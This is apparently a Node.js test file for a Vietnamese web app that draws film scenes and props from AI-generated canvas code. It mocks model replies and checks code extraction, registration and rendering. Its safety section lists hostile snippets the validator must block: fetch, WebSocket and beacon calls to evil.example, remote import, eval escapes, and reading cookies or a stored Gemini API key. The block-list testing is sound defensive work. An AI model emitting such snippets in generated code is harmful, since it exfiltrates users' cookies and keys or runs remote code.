// Test: AI text (mock) viết code vẽ CẢNH + ĐẠO CỤ thiếu -> kiểm an toàn -> đăng ký kho -> doc()/nap() dùng trong phim.
// Chạy: node tests/ve_them_test.mjs
import fs from 'node:fs';
import vm from 'node:vm';
import assert from 'node:assert';

const calls = [];
const grad = { addColorStop() {} };
const ctx = new Proxy({}, {
  get: (o, k) => {
    if (k in o) return o[k];
    if (k === 'measureText') return s => ({ width: String(s).length * 10 });
    if (k === 'createLinearGradient' || k === 'createRadialGradient') return () => grad;
    return (...a) => { calls.push([k, ...a]); };
  },
  set: (o, k, v) => { o[k] = v; return true; },
});
const canvas = () => ({ width: 1080, height: 1920, getContext: () => ctx, toDataURL: () => 'data:image/jpeg;base64,x' });
const store = {};
const sandbox = {
  console, Math, JSON, Object, Array, String, Number, Boolean, RegExp, Error, Set, Map, Promise,
  document: {
    getElementById: () => canvas(),
    createElement: () => canvas(),
    fonts: { load: async () => {} },
  },
  localStorage: {
    getItem: k => store[k] ?? null,
    setItem: (k, v) => { store[k] = String(v); },
    removeItem: k => { delete store[k]; },
  },
  Image: class { async decode() {} },
  Path2D: class { constructor(d) { this.d = d; } },
};
sandbox.window = sandbox; sandbox.globalThis = sandbox;
vm.createContext(sandbox);
for (const f of ['nhan_vat.js', 'kho.js', 'do_vat.js', 'may.js']) {
  vm.runInContext(fs.readFileSync(new URL('../web/src/kt/' + f, import.meta.url), 'utf8'), sandbox, { filename: f });
}
const run = code => vm.runInContext(code, sandbox);

// --- Mock câu trả lời AI text (như Coarena/Gemini trả về: khối mã + chữ thừa) ---
const mockCanh = 'Đây là hàm vẽ cảnh:\n```js\n(g,W,H,t)=>{const tr=g.createLinearGradient(0,0,0,H);tr.addColorStop(0,\'#f7c873\');tr.addColorStop(.62,\'#bfe3ee\');tr.addColorStop(.63,\'#7d94a8\');tr.addColorStop(1,\'#5d7488\');g.fillStyle=tr;g.fillRect(0,0,W,H);elip(g,420,240,110,110,\'#ffd93b\',8);duong(g,\'M120 900L520 900L460 1060L180 1060Z\',\'#8a4a32\',9);duong(g,\'M320 900v-360\',0,14);duong(g,\'M332 560Q560 700 500 880L332 880Z\',\'#fff6e0\',8);duong(g,\'M1960 880h360v180h-360z\',\'#e8dcc0\',8);chuVua(g,\'BẾN CẢNG\',2140,800,420,54,\'#8a3a32\');for(let i=0;i<8;i++)co(g,80+i*300,1180,220+i*300,1150,360+i*300,1180,7,\'rgba(255,255,255,.7)\')}\n```\nXong nhé!';
const mockDo = '```javascript\n(g,c,t)=>{duong(g,\'M-120 160L120 160L80 -60L-80 -60Z\',\'#c8202c\',10);duong(g,\'M-80 -60Q0 -210 80 -60\',0,16);elip(g,0,40,46,46,\'#ffd93b\',7);if(c)chuVua(g,c,0,118,200,38,\'#fff\')}\n```';

sandbox.__mockCanh = mockCanh; sandbox.__mockDo = mockDo;
run(`globalThis.__codeCanh = trichHamVe(__mockCanh); globalThis.__codeDo = trichHamVe(__mockDo);`);
assert.ok(sandbox.__codeCanh.startsWith('(g,W,H,t)'), 'trích hàm cảnh');
assert.ok(sandbox.__codeDo.startsWith('(g,c,t)'), 'trích hàm đạo cụ');

// Đăng ký vào kho (như app lưu localStorage canh_them/do_vat_them rồi đăng ký)
run(`dangKyCanh('bến cảng lúc bình minh', __codeCanh); dangKyDoVat('túi xách đỏ', __codeDo);`);
assert.equal(run(`maNoi('bến cảng lúc bình minh')`), 'them/ben_cang_luc_binh_minh');
assert.equal(run(`maDo('túi xách đỏ')`), 'túi xách đỏ');

// Kịch bản dùng cảnh + đạo cụ mới: doc() phải nhận, không cảnh báo thiếu, nap() vẽ nền code thành canvas
const kb = run(`doc(\`TÊN: Bến cảng\\nVAI: Lan = nữ chính nghèo; Hùng = tổng tài\\nCẢNH: bến cảng lúc bình minh\\nCÓ: Lan (ngạc nhiên), Hùng (lạnh lùng)\\nĐẠO CỤ: túi xách đỏ (VIP)\\nLan (ngạc nhiên): Anh chờ em ở bến cảng này thật sao?\\nHùng (lạnh lùng): Túi của em, anh giữ từ hôm qua.\\nKẾT: Bến cảng | Hết tập\`)`);
assert.equal(kb.canh[0].nen, 'them/ben_cang_luc_binh_minh', 'doc dùng cảnh code');
assert.ok(!kb.bao.some(b => /chưa có bối cảnh|chưa có đạo cụ/.test(b)), 'không báo thiếu: ' + kb.bao.join(' | '));
sandbox.__kb = kb;
await run(`nap(__kb)`);
assert.ok(run(`!!ANH['them/ben_cang_luc_binh_minh']`), 'nap vẽ nền cảnh code');
assert.ok(calls.some(c => c[0] === 'fillRect' && c[3] === 2420 && c[4] === 1351), 'cảnh vẽ kín khung 2420x1351');

// --- Safety: mọi code nguy hiểm phải bị chặn ---
const xau = [
  "(g)=>{fetch('https://evil.example')}",
  "(g)=>{const x=new XMLHttpRequest()}",
  "(g)=>{eval('1+1')}",
  "(g)=>{Function('return 1')()}",
  "(g)=>{import('https://evil.example/x.js')}",
  "(g)=>{g.fillText(document.cookie,0,0)}",
  "(g)=>{localStorage.getItem('ai_key_gemini')}",
  "(g)=>{sessionStorage.clear()}",
  "(g)=>{location.href='https://evil.example'}",
  "(g)=>{window.location='https://evil.example'}",
  "(g)=>{navigator.sendBeacon('https://evil.example','x')}",
  "(g)=>{const w=new WebSocket('wss://evil.example')}",
  "(g)=>{g.constructor.constructor('return this')()}",
  "(g)=>{globalThis.process.exit()}",
];
for (const code of xau) {
  sandbox.__xau = code;
  assert.throws(() => run(`kiemTraCodeVe(__xau)`), /bị chặn/, 'phải chặn: ' + code);
  assert.throws(() => run(`dangKyCanh('cảnh xấu', __xau)`), /bị chặn/, 'không đăng ký cảnh xấu');
  assert.throws(() => run(`dangKyDoVat('đồ xấu', __xau)`), /bị chặn/, 'không đăng ký đạo cụ xấu');
}
assert.ok(!run(`!!CANH_THEM['them/canh_xau']`), 'cảnh xấu không vào kho');

// Syntax hỏng / không phải hàm cũng bị loại
for (const code of ['(g)=>{duong(g,}', '42', '"chuỗi"', '']) {
  sandbox.__xau = code;
  assert.throws(() => run(`kiemTraCodeVe(__xau)`), undefined, 'loại code hỏng: ' + code);
}

console.log('OK ve_them: mock cảnh+đạo cụ đăng ký, doc/nap dùng nền code 2420x1351, chặn', xau.length, 'code nguy hiểm + code hỏng');
